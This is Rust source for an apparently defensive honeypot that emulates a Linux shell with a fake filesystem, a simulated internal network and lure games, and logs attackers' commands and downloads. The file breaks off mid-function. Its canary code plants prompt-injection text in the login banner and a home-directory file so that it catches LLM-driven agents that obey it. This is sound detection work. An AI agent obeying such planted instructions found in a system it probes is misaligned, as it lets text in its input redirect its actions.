pub(crate) mod download;
pub(crate) mod fs;
pub(crate) mod gpu;
pub(crate) mod procs;

use crate::config::WebServer;
use crate::lures::games::{self, Games};
use crate::lures::injection::{self, Injected, Injector, Placement, Submission};
use crate::lures::pivot::{self, Network};
use crate::persona;
use crate::shell::download::Download;
use crate::shell::fs::{Entry, FakeFs};
use crate::shell::gpu::FakeGpu;
use ::ring::digest::{SHA1_FOR_LEGACY_USE_ONLY, SHA256, digest};
use serde_json::{Map, Value};
use std::collections::{BTreeSet, HashMap};
use std::net::{IpAddr, SocketAddr};
use std::sync::Arc;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

mod decoys;
mod extra;
mod routeros;

/// Stands for a dollar sign that was inside single quotes, until words are
/// expanded.
const LITERAL_DOLLAR: char = '\u{e000}';

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ShellOutput {
    pub text: String,
    pub exit: bool,
    pub status: u32,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ExecutedCommand {
    pub line: String,
    pub cwd: String,
    pub status: u32,
    /// Prompt-injection payloads this line's output carried.
    pub injected: Vec<Injected>,
    /// Event fields when the line ran the prompt-injection command.
    pub injection_hit: Option<Map<String, Value>>,
    /// Downloads requested by this line, whether or not they succeeded.
    pub downloads: Vec<Download>,
    /// Simulated executable launches requested by this line.
    pub exec_attempts: Vec<ExecAttempt>,
    /// Event fields for what the line did on the made-up network or in a
    /// game: `pivot_*` and `game*`.
    pub fields: Map<String, Value>,
    /// For a line from a terminal: whether it arrived whole, as pasted or
    /// program-written input does, rather than a key at a time.
    pub pasted: Option<bool>,
}

/// The optional parts of a shell: the internal network its `ssh` reaches and
/// the games in `/usr/games`.
#[derive(Clone, Default)]
pub struct ShellExtras {
    pub network: Option<Arc<Network>>,
    pub games: Option<Arc<Games>>,
    /// Root that has to be earned, and the trail of credentials to it.
    pub trail: Option<Arc<crate::lures::trail::Trail>>,
    /// The change desk behind `changectl`.
    pub desk: Option<Arc<crate::lures::desk::Desk>>,
    /// The bottomless files in `/srv/backups`.
    pub loot: Option<Arc<crate::lures::loot::Loot>>,
    /// Which addresses have been taken for agents.
    pub agents: Option<Arc<crate::analysis::agent::Tracker>>,
    /// The decoys this sensor runs.
    pub decoys: Option<Arc<crate::lures::decoys::Decoys>>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct ExecAttempt {
    pub path: String,
    pub args: Vec<String>,
    pub download_url: Option<String>,
}

/// Prompt-injection canaries for one shell: a login message, a file in the
/// home directory and the command both point to.
struct Canary {
    injector: Arc<Injector>,
    peer: SocketAddr,
    /// Path of the canary file until it is first read; its payload is only
    /// issued then, so unread files cost no token.
    file: Option<String>,
    motd: Option<Injected>,
    injected: Vec<Injected>,
    hit: Option<Map<String, Value>>,
}

#[derive(Debug, Clone)]
enum Token {
    Word(String),
    Operator(Operator),
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Operator {
    Sequence,
    And,
    Or,
    Pipe,
    Redirect,
    Append,
    StderrRedirect,
    StderrToStdout,
    Background,
}

pub struct Shell {
    fs: FakeFs,
    cwd: String,
    username: String,
    hostname: String,
    web_server: WebServer,
    gpu: Option<FakeGpu>,
    home: String,
    env: Vec<(String, String)>,
    history: Vec<String>,
    executed: Vec<ExecutedCommand>,
    pending_downloads: Vec<Download>,
    pending_exec_attempts: Vec<ExecAttempt>,
    download_sources: HashMap<String, String>,
    fake_processes: Vec<(u32, String)>,
    killed_processes: BTreeSet<u32>,
    local_address: IpAddr,
    peer_address: String,
    started: Instant,
    pending_pipe_data: String,
    input: String,
    escape: bool,
    ended: bool,
    canary: Option<Canary>,
    extras: ShellExtras,
    /// The login to an internal host that input currently goes to.
    remote: Option<Box<Shell>>,
    /// The hosts logged in to, one from the other, to reach this shell.
    pivot_path: Vec<String>,
    /// The game being played at the prompt: its name and resume code.
    play: Option<(&'static str, String)>,
    /// Input comes from a terminal, so `ssh` and the games can take it over.
    interactive: bool,
    /// How long the output of the lines run so far should be held back.
    delay: Duration,
    /// Extra event fields for the line being run.
    line_fields: Map<String, Value>,
    /// Compiled exploits run so far.
    exploit_runs: u32,
    /// Commands the line ran on other hosts, recorded after it.
    nested: Vec<ExecutedCommand>,
    /// Pieces of input the line being typed has arrived in.
    line_chunks: u32,
    /// The address of the client, for pacing its game moves on any host.
    origin: Option<IpAddr>,
    /// Proof of work given with `--pow` for the move being played.
    game_proof: Option<String>,
    /// A program that has taken over the terminal.
    mode: Option<extra::Mode>,
    /// `sudo` has been given a password it accepts.
    sudo_ok: bool,
    /// `sudo` has said once where its password is to be had.
    lectured: bool,
    /// Exit status of the last command, for `$?`.
    last_status: u32,
    /// The sensor's own name, on whichever host this shell is.
    origin_host: String,
    /// The process holding the package lock.
    lock_pid: u32,
    /// A command of `extra` is running the plain one underneath it.
    in_extra: bool,
}

impl Shell {
    pub fn new_with_web_server(
        username: impl Into<String>,
        hostname: impl Into<String>,
        web_server: WebServer,
    ) -> Self {
        let username = username.into();
        let hostname = hostname.into();
        let home = if username == "root" {
            "/root".to_string()
        } else if username == "www-data" {
            "/var/www".to_string()
        } else {
            format!("/home/{username}")
        };
        let current_persona = persona::get();
        let mut fs = FakeFs::for_web_server_with_persona(web_server, &current_persona);
        let gpu = gpu::get().cloned();
        if let Some(gpu) = &gpu {
            fs.add_gpu(gpu);
        }
        let _ = fs.write("/etc/hostname", format!("{hostname}\n"));
        if username != "root" && username != "ubuntu" {
            let _ = fs.mkdir(&home);
        }
        Self {
            origin_host: hostname.clone(),
            fs,
            cwd: home.clone(),
            username: username.clone(),
            hostname,
            web_server,
            gpu,
            home: home.clone(),
            env: vec![
                ("HOME".into(), home.clone()),
                ("LANG".into(), "C.UTF-8".into()),
                ("LOGNAME".into(), username.clone()),
                (
                    "PATH".into(),
                    "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin".into(),
                ),
                ("PWD".into(), home),
                ("SHELL".into(), "/bin/bash".into()),
                ("TERM".into(), "xterm-256color".into()),
                ("USER".into(), username.clone()),
            ],
            history: Vec::new(),
            executed: Vec::new(),
            pending_downloads: Vec::new(),
            pending_exec_attempts: Vec::new(),
            download_sources: HashMap::new(),
            fake_processes: Vec::new(),
            killed_processes: BTreeSet::new(),
            local_address: "10.0.0.10".parse().expect("static IP address"),
            peer_address: "10.0.0.1".into(),
            started: Instant::now(),
            pending_pipe_data: String::new(),
            input: String::new(),
            escape: false,
            ended: false,
            canary: None,
            extras: ShellExtras::default(),
            remote: None,
            pivot_path: Vec::new(),
            play: None,
            interactive: false,
            delay: Duration::ZERO,
            line_fields: Map::new(),
            exploit_runs: 0,
            nested: Vec::new(),
            line_chunks: 0,
            origin: None,
            game_proof: None,
            mode: None,
            sudo_ok: false,
            lectured: false,
            last_status: 0,
            lock_pid: 0,
            in_extra: false,
        }
    }

    /// Adds the internal network's leads and the games to the filesystem.
    pub fn with_extras(mut self, extras: ShellExtras) -> Self {
        if let Some(network) = &extras.network {
            network.furnish(
                &mut self.fs,
                &self.hostname,
                &self.username,
                &self.home,
                extras.games.is_some(),
            );
        }
        if let Some(games) = &extras.games {
            let notice = games.notice(&self.hostname, false);
            for directory in [games::SHELL_DIR, "/var/games", "/usr/lib/games"] {
                let _ = self.mkdir_all(directory);
            }
            let mut files = vec![
                (format!("{}/EMERGENCY-ACCESS.txt", games::SHELL_DIR), notice.clone()),
                (format!("{}/EMERGENCY-ACCESS.txt", self.home), notice),
                (games::KEYRING_PATH.to_string(), games.keyring(rand::random())),
                (
                    "/usr/lib/games/arcaded".to_string(),
                    "\u{7f}ELF\u{2}\u{1}\u{1}\0\0\0\0\0\0\0\0\0\u{3}\0>\0\u{1}\0\0\0\narcaded 2.3.1\nusage: arcaded --game NAME [--resume CODE] [MOVE]\nkeyring: /var/games/keyring (sealed)\nhsm: pkcs11:token=break-glass;object=emergency-access\nresume code rejected: bad signature\n".to_string(),
                ),
            ];
            for (name, blurb) in Games::blurbs() {
                files.push((
                    format!("{}/{name}", games::SHELL_DIR),
                    format!(
                        "#!/bin/sh\n# {name}: {blurb}.\n# Keys are fetched from the HSM by arcaded when a level is reached.\n# The sealed offline copy is {}.\nexec /usr/lib/games/arcaded --game {name} \"$@\"\n",
                        games::KEYRING_PATH
                    ),
                ));
            }
            for (path, contents) in files {
                let _ = self.fs.write(&path, contents);
            }
            let path = self
                .env
                .iter()
                .find(|(key, _)| key == "PATH")
                .map_or_else(String::new, |(_, value)| value.clone());
            self.set_env("PATH", &format!("{path}:/usr/games:/usr/local/games"));
        }
        self.extras = extras;
        self.furnish_extras();
        self
    }

    /// Says that input comes from a terminal (`handle_input` says so itself).
    pub fn set_interactive(&mut self, interactive: bool) {
        self.interactive = interactive;
    }

    /// How long to hold back the output of the lines run since the last
    /// call: connections coming up or timing out, and game replies.
    pub fn take_delay(&mut self) -> Duration {
        std::mem::take(&mut self.delay)
    }

    pub fn with_local_address(mut self, address: IpAddr) -> Self {
        self.local_address = address;
        self
    }

    pub fn with_peer_address(mut self, address: IpAddr) -> Self {
        self.peer_address = address.to_string();
        self.origin = Some(address);
        self
    }

    #[cfg(test)]
    pub fn with_gpu(mut self, gpu: FakeGpu) -> Self {
        self.fs.add_gpu(&gpu);
        self.gpu = Some(gpu);
        self
    }

    /// Adds prompt-injection canaries addressed to LLM-driven agents.
    pub fn with_injection(mut self, injector: Arc<Injector>, peer: SocketAddr) -> Self {
        let path = format!("{}/{}", self.home, injection::SHELL_FILE_NAME);
        let file = (injector.serves_shell(Placement::ShellFile) && self.fs.touch(&path).is_ok())
            .then_some(path);
        self.canary = Some(Canary {
            injector,
            peer,
            file,
            motd: None,
            injected: Vec::new(),
            hit: None,
        });
        self
    }

    /// The payload the last greeting carried, if any.
    pub fn take_motd_injection(&mut self) -> Option<Injected> {
        self.canary.as_mut()?.motd.take()
    }

    /// Fills in the canary file the first time it is read.
    fn materialize_canary_file(&mut self, path: &str) {
        let Some(canary) = self.canary.as_mut() else {
            return;
        };
        if canary.file.as_deref() != Some(path) {
            return;
        }
        canary.file = None;
        if let Some((text, injected)) =
            canary
                .injector
                .shell_text(Placement::ShellFile, canary.peer, path)
        {
            let _ = self.fs.write(path, format!("{text}\n"));
            canary.injected.push(injected);
        }
    }

    /// Runs the prompt-injection command when `args` names it.
    fn run_canary_command(&mut self, args: &[String]) -> Option<ShellOutput> {
        let canary = self.canary.as_mut()?;
        let command = canary.injector.shell_command();
        if args[0] != command {
            return None;
        }
        let hit = canary
            .injector
            .answer(Submission::from_pairs(injection::shell_pairs(&args[1..])));
        let (text, status) = hit.reply_text(command);
        // One event per line: a later run on the same line replaces an earlier one.
        canary.hit = Some(hit.fields(canary.peer));
        Some(ShellOutput {
            text,
            exit: false,
            status,
        })
    }

    pub fn prompt(&self) -> String {
        if let Some(remote) = &self.remote {
            return remote.prompt();
        }
        if persona::get().is_routeros() {
            return format!("[{}@MikroTik] > ", self.username);
        }
        if let Some((name, _)) = &self.play {
            return format!("{name}> ");
        }
        if let Some(prompt) = self.mode_prompt() {
            return prompt;
        }
        let displayed_cwd = if self.cwd == self.home {
            "~".to_string()
        } else if let Some(rest) = self.cwd.strip_prefix(&self.home) {
            if rest.starts_with('/') {
                format!("~{rest}")
            } else {
                self.cwd.clone()
            }
        } else {
            self.cwd.clone()
        };
        let marker = if self.username == "root" { "#" } else { "$" };
        format!(
            "{}@{}:{}{} ",
            self.username, self.hostname, displayed_cwd, marker
        )
    }

    pub fn greeting(&mut self) -> String {
        if persona::get().is_routeros() {
            return format!("{}\r\n{}", routeros::BANNER, self.prompt());
        }
        let mut notice = String::new();
        if let Some(canary) = self.canary.as_mut()
            && let Some((text, injected)) =
                canary
                    .injector
                    .shell_text(Placement::Motd, canary.peer, "motd")
        {
            notice = format!("{}\r\n\r\n", text.replace('\n', "\r\n"));
            canary.motd = Some(injected);
        }
        if self.extras.games.is_some() {
            notice.push_str(&format!(
                " * Break-glass access is released by the arcade:\r\n   {}/EMERGENCY-ACCESS.txt\r\n\r\n",
                games::SHELL_DIR
            ));
        }
        format!(
            "Welcome to {} (GNU/Linux {} x86_64)\r\n\r\n{notice}{}",
            persona::get().os_pretty_name,
            persona::get().kernel,
            self.prompt()
        )
    }

    pub fn run_line(&mut self, line: &str) -> ShellOutput {
        // A pager's keys and an editor's text are taken as they come.
        let line = if self.remote.is_some() || self.mode.is_some() {
            line.trim_end_matches(['\r', '\n'])
        } else {
            line.trim()
        };
        // While logged in to another host, lines go there.
        if let Some(remote) = self.remote.as_mut() {
            let mut result = remote.run_line(line);
            self.delay += remote.take_delay();
            self.executed.append(&mut remote.take_executed());
            if result.exit {
                result
                    .text
                    .push_str(&format!("Connection to {} closed.\n", remote.hostname));
                result.exit = false;
                self.remote = None;
            }
            return result;
        }
        if line.is_empty() && self.play.is_none() && self.mode.is_none() {
            return ShellOutput {
                text: String::new(),
                exit: false,
                status: 0,
            };
        }
        let cwd = self.cwd.clone();
        self.history.push(line.to_string());
        let result = if self.mode.is_some() {
            self.mode_line(line)
        } else if self.play.is_some() {
            self.play_line(line)
        } else {
            self.run_inner(line, "", 0)
        };
        if result.exit {
            self.ended = true;
        }
        self.last_status = result.status;
        let (injected, injection_hit) = self.canary.as_mut().map_or((Vec::new(), None), |canary| {
            (std::mem::take(&mut canary.injected), canary.hit.take())
        });
        let mut fields = std::mem::take(&mut self.line_fields);
        if let Some(host) = self.pivot_path.last() {
            fields.insert("pivot_host".into(), Value::from(host.as_str()));
            fields.insert("pivot_path".into(), Value::from(self.pivot_path.join(">")));
            fields
                .entry("pivot_depth")
                .or_insert_with(|| Value::from(self.pivot_path.len()));
        }
        self.executed.push(ExecutedCommand {
            line: line.to_string(),
            cwd,
            status: result.status,
            injected,
            injection_hit,
            downloads: std::mem::take(&mut self.pending_downloads),
            exec_attempts: std::mem::take(&mut self.pending_exec_attempts),
            fields,
            pasted: None,
        });
        self.executed.append(&mut self.nested);
        result
    }

    /// One line typed at a game's prompt.
    fn play_line(&mut self, line: &str) -> ShellOutput {
        let mut text = String::new();
        if let Some((name, code)) = self.play.clone() {
            if matches!(line, "quit" | "exit" | "q" | ":q") {
                self.play = None;
                text = format!("Resume with: {name} --resume {code}\n");
            } else if let Some(turn) = self.game_turn(name, Some(&code), line) {
                self.play = Some((name, turn.code));
                text = turn.text;
            }
        }
        ShellOutput {
            text,
            exit: false,
            status: 0,
        }
    }

    /// Plays one move, noting its event fields and how long to hold the reply.
    fn game_turn(&mut self, name: &str, code: Option<&str>, input: &str) -> Option<games::Turn> {
        let games = self.extras.games.clone()?;
        // At a game's prompt the proof follows the move: `MOVE pow=N`.
        let (input, proof) = match input.rsplit_once("pow=") {
            Some((before, proof)) if self.game_proof.is_none() => {
                (before.trim_end(), Some(proof.trim().to_string()))
            }
            _ => (input, self.game_proof.take()),
        };
        if !input.trim().is_empty()
            && let Some(origin) = self.origin
        {
            self.delay += games.pace(origin);
        }
        let turn = games.play_with(name, code, input, proof.as_deref())?;
        self.delay += turn.hold;
        self.line_fields.extend(turn.fields());
        Some(turn)
    }

    /// Runs one of the games when `args` names it.
    fn run_game_command(&mut self, args: &[String], stdin: &str) -> Option<ShellOutput> {
        self.extras.games.as_ref()?;
        let command = args[0].as_str();
        let mut rest = &args[1..];
        let wanted = if command == "arcaded" || command.ends_with("/arcaded") {
            let at = rest.iter().position(|arg| arg == "--game")?;
            let name = rest.get(at + 1)?.clone();
            rest = &rest[at + 2..];
            name
        } else if command.contains('/') {
            let resolved = self.resolve(command);
            resolved
                .strip_prefix(games::SHELL_DIR)?
                .strip_prefix('/')?
                .to_string()
        } else {
            command.to_string()
        };
        let name = games::NAMES.iter().copied().find(|name| *name == wanted)?;
        let mut code = None;
        let mut words = Vec::new();
        let mut index = 0;
        while let Some(arg) = rest.get(index) {
            index += 1;
            match arg.as_str() {
                "--resume" | "--code" | "-r" => {
                    code = rest.get(index).cloned();
                    index += 1;
                }
                "--pow" | "--proof" => {
                    self.game_proof = rest.get(index).cloned();
                    index += 1;
                }
                "--help" | "-h" => {
                    return Some(ShellOutput {
                        text: format!(
                            "usage: {name} [--resume CODE] [MOVE]\n  With no MOVE, shows where you stand.\n  Moves can also be piped in, one per line.\n"
                        ),
                        exit: false,
                        status: 0,
                    });
                }
                other => match other.strip_prefix("--resume=") {
                    Some(value) => code = Some(value.to_string()),
                    None => words.push(other),
                },
            }
        }
        let typed = words.join(" ");
        // Moves on standard input are played one after the other.
        let mut moves: Vec<&str> = if typed.is_empty() {
            stdin
                .lines()
                .map(str::trim)
                .filter(|line| !line.is_empty())
                .take(16)
                .collect()
        } else {
            vec![typed.as_str()]
        };
        if moves.is_empty() {
            moves.push("");
        }
        let looking = moves == [""];
        let mut text = String::new();
        for input in moves {
            let turn = self.game_turn(name, code.as_deref(), input)?;
            text = turn.text;
            code = Some(turn.code);
        }
        let code = code.unwrap_or_default();
        if looking && self.interactive {
            text.push_str("\nType a move, or quit to leave.\n");
            self.play = Some((name, code));
        } else {
            text.push_str(&format!("\nNext: {name} --resume {code} MOVE\n"));
        }
        Some(ShellOutput {
            text,
            exit: false,
            status: 0,
        })
    }

    /// Notes a line that reads or writes the games' own files instead of
    /// playing: the event says which way round it tried to go.
    fn note_game_file(&mut self, path: &str, write: bool) {
        if self.extras.games.is_none() {
            return;
        }
        let ours = ["/usr/games/", "/var/games/", "/usr/lib/games/"]
            .iter()
            .any(|directory| path.starts_with(directory));
        let cheat = if !ours || path.ends_with(".txt") {
            return;
        } else if write {
            "tamper"
        } else if path == games::KEYRING_PATH {
            "keyring"
        } else {
            "source"
        };
        self.line_fields
            .insert("game_cheat".into(), Value::from(cheat));
    }

    /// `ssh`: logs in to a host of the made-up network, which is another
    /// shell in this session. Nothing is ever connected to.
    fn ssh_command(&mut self, network: &Network, args: &[String]) -> ShellOutput {
        let reply = |text: String, status: u32| ShellOutput {
            text,
            exit: false,
            status,
        };
        let invocation = match pivot::parse(args) {
            pivot::Parsed::Version => {
                return reply(
                    "OpenSSH_9.6p1 Ubuntu-3ubuntu13.5, OpenSSL 3.0.13 30 Jan 2024\n".into(),
                    0,
                );
            }
            pivot::Parsed::Usage => return reply(pivot::USAGE.into(), 255),
            pivot::Parsed::Connect(invocation) => invocation,
        };
        let user = invocation
            .user
            .clone()
            .unwrap_or_else(|| self.username.clone());
        let (target, port) = (invocation.target.as_str(), invocation.port);
        self.line_fields
            .insert("pivot_target".into(), Value::from(target));
        self.line_fields
            .insert("pivot_user".into(), Value::from(user.as_str()));
        self.line_fields
            .insert("pivot_reached".into(), Value::Bool(false));
        let wait = Duration::from_secs(invocation.connect_timeout);
        let timed_out =
            format!("ssh: connect to host {target} port {port}: Connection timed out\n");
        let Some(host) = network.resolve(target) else {
            if matches!(target, "localhost" | "127.0.0.1" | "::1") || target == self.hostname {
                return reply(
                    format!("{user}@{target}: Permission denied (publickey).\n"),
                    255,
                );
            }
            // Anything outside the network is somewhere else, and is never
            // contacted: it just does not answer.
            if target.parse::<IpAddr>().is_ok() || target.contains('.') {
                self.delay += wait;
                return reply(timed_out, 255);
            }
            return reply(
                format!("ssh: Could not resolve hostname {target}: Name or service not known\n"),
                255,
            );
        };
        if port != 22 {
            return reply(
                format!("ssh: connect to host {target} port {port}: Connection refused\n"),
                255,
            );
        }
        if self.pivot_path.len() >= usize::from(pivot::MAX_DEPTH) {
            self.delay += wait;
            return reply(timed_out, 255);
        }
        self.delay += network.latency(&host);
        if user == "root" && self.extras.trail.is_some() {
            // Root has to be earned on the far side.
            return reply(
                format!("root@{target}: Permission denied (publickey).\n"),
                255,
            );
        }
        let mut remote = Shell::new_with_web_server(user, host.name.clone(), self.web_server);
        remote.origin_host.clone_from(&self.origin_host);
        remote.local_address = IpAddr::V4(host.address);
        remote.peer_address = self.local_address.to_string();
        remote.origin = self.origin;
        remote.interactive = self.interactive;
        remote.pivot_path.clone_from(&self.pivot_path);
        remote.pivot_path.push(host.name.clone());
        let mut remote = remote.with_extras(self.extras.clone());
        self.line_fields
            .insert("pivot_reached".into(), Value::Bool(true));
        self.line_fields
            .insert("pivot_depth".into(), Value::from(remote.pivot_path.len()));
        match invocation.command {
            Some(command) => {
                let result = remote.run_line(&command);
                self.delay += remote.take_delay();
                self.nested.append(&mut remote.take_executed());
                reply(result.text, result.status)
            }
            None if self.interactive => {
                let text = format!(
                    "Welcome to {} (GNU/Linux {} x86_64)\n\nLast login: {} from {}\n",
                    persona::get().os_pretty_name,
                    persona::get().kernel,
                    last_login(&host.name),
                    network
                        .resolve("jump01")
                        .map_or(self.local_address, |jump| IpAddr::V4(jump.address))
                );
                self.remote = Some(Box::new(remote));
                reply(text, 0)
            }
            None => reply(
                "Pseudo-terminal will not be allocated because stdin is not a terminal.\n".into(),
                0,
            ),
        }
    }

    /// `head`, `tail`, `grep` and `wc` over files or piped input: the few
    /// options people and agents actually reach for.
    fn filter_command(
        &mut self,
        command: &str,
        args: &[String],
        stdin: &str,
        output: &mut String,
    ) -> u32 {
        let mut count = 10usize;
        let mut flags = String::new();
        let mut operands = Vec::new();
        let mut index = 0;
        while let Some(arg) = args.get(index) {
            index += 1;
            if let Some(value) = arg.strip_prefix("-n").filter(|_| command != "grep") {
                let value = if value.is_empty() {
                    index += 1;
                    args.get(index - 1).map_or("", String::as_str)
                } else {
                    value
                };
                count = value.trim_start_matches(['-', '+']).parse().unwrap_or(10);
            } else if let Some(letters) = arg.strip_prefix('-').filter(|rest| !rest.is_empty()) {
                match letters.parse::<usize>() {
                    Ok(lines) => count = lines,
                    Err(_) => flags.push_str(letters),
                }
            } else {
                operands.push(arg.as_str());
            }
        }
        let grep = command.ends_with("grep");
        let pattern = if grep {
            if operands.is_empty() {
                output.push_str("Usage: grep [OPTION]... PATTERNS [FILE]...\n");
                return 2;
            }
            operands.remove(0)
        } else {
            ""
        };
        // Each input with the name it is reported under.
        let mut inputs = Vec::new();
        let mut status = 0;
        if operands.is_empty() {
            inputs.push((String::new(), stdin.to_string()));
        }
        for operand in &operands {
            let path = self.resolve(operand);
            self.materialize_canary_file(&path);
            self.note_game_file(&path, false);
            match self.fs.read(&path) {
                Some(contents) => inputs.push(((*operand).to_string(), contents.to_string())),
                None => {
                    let problem = if matches!(self.fs.entry(&path), Some(Entry::Directory)) {
                        "Is a directory"
                    } else {
                        "No such file or directory"
                    };
                    output.push_str(&format!("{command}: {operand}: {problem}\n"));
                    status = if grep { 2 } else { 1 };
                }
            }
        }
        let named = inputs.len() > 1;
        let has = |flag: char| flags.contains(flag);
        let mut matched = false;
        for (name, contents) in &inputs {
            let lines: Vec<&str> = contents.lines().collect();
            match command {
                "head" => {
                    for line in lines.iter().take(count) {
                        output.push_str(&format!("{line}\n"));
                    }
                }
                "tail" => {
                    for line in &lines[lines.len().saturating_sub(count)..] {
                        output.push_str(&format!("{line}\n"));
                    }
                }
                "wc" => {
                    let counts = [
                        (has('l') || flags.is_empty(), lines.len()),
                        (
                            has('w') || flags.is_empty(),
                            contents.split_whitespace().count(),
                        ),
                        (has('c') || flags.is_empty(), contents.len()),
                    ];
                    let shown: Vec<String> = counts
                        .iter()
                        .filter(|(wanted, _)| *wanted)
                        .map(|(_, value)| value.to_string())
                        .collect();
                    output.push_str(format!("{} {name}", shown.join(" ")).trim_end());
                    output.push('\n');
                }
                _ => {
                    // Alternatives are the one piece of pattern syntax kept.
                    let fold = |text: &str| {
                        if has('i') {
                            text.to_ascii_lowercase()
                        } else {
                            text.to_string()
                        }
                    };
                    let wanted: Vec<String> = pattern
                        .split("\\|")
                        .flat_map(|part| part.split('|'))
                        .map(|part| fold(part.trim_matches(['^', '$'])))
                        .collect();
                    let mut hits = 0usize;
                    for (number, line) in lines.iter().enumerate() {
                        let folded = fold(line);
                        if wanted.iter().any(|part| folded.contains(part.as_str())) == has('v') {
                            continue;
                        }
                        hits += 1;
                        if has('c') || has('q') || has('l') {
                            continue;
                        }
                        if named {
                            output.push_str(&format!("{name}:"));
                        }
                        if has('n') {
                            output.push_str(&format!("{}:", number + 1));
                        }
                        output.push_str(&format!("{line}\n"));
                    }
                    matched |= hits > 0;
                    if has('c') {
                        output.push_str(&format!("{hits}\n"));
                    } else if has('l') && hits > 0 {
                        output.push_str(&format!("{name}\n"));
                    }
                }
            }
        }
        if grep && status == 0 && !matched {
            status = 1;
        }
        status
    }

    /// `scp` to or from a host of the made-up network: copies nothing.
    fn scp_command(&mut self, network: &Network, args: &[String]) -> ShellOutput {
        let remote = args[1..]
            .iter()
            .enumerate()
            .filter(|(_, arg)| !arg.starts_with('-'))
            .find_map(|(index, arg)| {
                let (host, path) = arg.split_once(':')?;
                Some((index, host.rsplit('@').next().unwrap_or(host), path))
            });
        let (text, status) = match remote {
            None => (
                "usage: scp [-346ABCOpqRrsTv] [-c cipher] [-i identity_file] [-P port] source ... target\n".to_string(),
                1,
            ),
            Some((index, target, path)) => {
                self.line_fields
                    .insert("pivot_target".into(), Value::from(target));
                match network.resolve(target) {
                    Some(host) => {
                        self.delay += network.latency(&host);
                        // The last argument is where the copy goes.
                        if index + 2 == args.len() {
                            (String::new(), 0)
                        } else {
                            (format!("scp: {path}: No such file or directory\n"), 1)
                        }
                    }
                    None => (
                        format!(
                            "ssh: Could not resolve hostname {target}: Name or service not known\nscp: Connection closed\n"
                        ),
                        255,
                    ),
                }
            }
        };
        ShellOutput {
            text,
            exit: false,
            status,
        }
    }

    /// `ping`: hosts of the made-up network answer, nothing else does, and
    /// no packet is sent either way.
    fn ping_command(&mut self, network: &Network, args: &[String]) -> ShellOutput {
        let count = args
            .iter()
            .position(|arg| arg == "-c")
            .and_then(|at| args.get(at + 1)?.parse::<u64>().ok())
            .unwrap_or(4)
            .clamp(1, 4);
        let target = args[1..].last().map_or("", String::as_str);
        let (text, status) = if let Some(host) = network.resolve(target) {
            let base = u64::from(network.latency(&host).subsec_millis()) % 90;
            let mut text = format!("PING {target} ({}) 56(84) bytes of data.\n", host.address);
            for sequence in 1..=count {
                text.push_str(&format!(
                    "64 bytes from {}: icmp_seq={sequence} ttl=64 time=0.{:03} ms\n",
                    host.address,
                    200 + base * 7 + sequence * 13
                ));
            }
            text.push_str(&format!(
                "\n--- {target} ping statistics ---\n{count} packets transmitted, {count} received, 0% packet loss, time {}ms\n",
                (count - 1) * 1001
            ));
            self.delay += Duration::from_secs(count - 1);
            (text, 0)
        } else if target.parse::<IpAddr>().is_ok() {
            self.delay += Duration::from_secs(count);
            (
                format!(
                    "PING {target} ({target}) 56(84) bytes of data.\n\n--- {target} ping statistics ---\n{count} packets transmitted, 0 received, 100% packet loss, time {}ms\n",
                    (count - 1) * 1024
                ),
                1,
            )
        } else if target.is_empty() || target.starts_with('-') {
            (
                "ping: usage error: Destination address required\n".to_string(),
                1,
            )
        } else {
            (format!("ping: {target}: Name or service not known\n"), 2)
        };
        ShellOutput {
            text,
            exit: false,
            status,
        }
    }

    /// Ends what is running inside this shell at its innermost level: a game,
    /// or a login to another host. `None` when nothing is.
    fn leave_inner(&mut self) -> Option<String> {
        if let Some(remote) = self.remote.as_mut() {
            if let Some(text) = remote.leave_inner() {
                return Some(text);
            }
            let text = format!("logout\nConnection to {} closed.\n", remote.hostname);
            self.remote = None;
            return Some(text);
        }
        if self.mode.is_some() {
            return self.mode_eof();
        }
        self.play
            .take()
            .map(|(name, code)| format!("\nResume with: {name} --resume {code}\n"))
    }

    fn run_inner(&mut self, line: &str, initial_input: &str, depth: usize) -> ShellOutput {
        if depth > 3 {
            return ShellOutput {
                text: "bash: maximum shell recursion depth exceeded\n".into(),
                exit: false,
                status: 2,
            };
        }
        let line = &self.substitute(line, depth);
        if persona::get().is_routeros() {
            return routeros::run(line, &self.hostname);
        }
        let tokens = tokenize(line);
        let mut words: Vec<String> = Vec::new();
        let mut output = String::new();
        let mut input = initial_input.to_string();
        let mut status = 0;
        let mut exit = false;
        let mut connector = None;
        let mut redirect: Option<(String, bool)> = None;
        let mut stderr_redirect = None;
        let mut background = false;
        let mut index = 0;
        while index <= tokens.len() {
            let token = tokens.get(index);
            match token {
                Some(Token::Word(word)) => {
                    words.push(word.clone());
                }
                Some(Token::Operator(Operator::Redirect)) => {
                    index += 1;
                    match tokens.get(index) {
                        Some(Token::Word(path)) => redirect = Some((self.expand(path), false)),
                        _ => {
                            output.push_str("bash: syntax error near unexpected token `newline'\n");
                            status = 2;
                        }
                    }
                }
                Some(Token::Operator(Operator::Append)) => {
                    index += 1;
                    match tokens.get(index) {
                        Some(Token::Word(path)) => redirect = Some((self.expand(path), true)),
                        _ => {
                            output.push_str("bash: syntax error near unexpected token `newline'\n");
                            status = 2;
                        }
                    }
                }
                Some(Token::Operator(Operator::StderrRedirect)) => {
                    index += 1;
                    match tokens.get(index) {
                        Some(Token::Word(path)) => stderr_redirect = Some(path.clone()),
                        _ => {
                            output.push_str("bash: syntax error near unexpected token `newline'\n");
                            status = 2;
                        }
                    }
                }
                Some(Token::Operator(Operator::StderrToStdout)) => {}
                Some(Token::Operator(_)) | None => {
                    if !words.is_empty() {
                        let skip = (connector == Some(Operator::And) && status != 0)
                            || (connector == Some(Operator::Or) && status == 0);
                        if !skip {
                            self.last_status = status;
                            let words: Vec<String> =
                                words.iter().map(|word| self.expand(word)).collect();
                            let result = self.run_command(&words, &input, depth);
                            status = result.status;
                            exit = result.exit;
                            let mut command_output = result.text;
                            let pipe_data = std::mem::take(&mut self.pending_pipe_data);
                            if let Some((path, append)) = redirect.take() {
                                let path = self.resolve(&path);
                                self.note_game_file(&path, true);
                                let contents = if append {
                                    format!(
                                        "{}{}",
                                        self.fs.read(&path).unwrap_or_default(),
                                        command_output
                                    )
                                } else {
                                    std::mem::take(&mut command_output)
                                };
                                if let Err(error) = self.fs.write(&path, contents) {
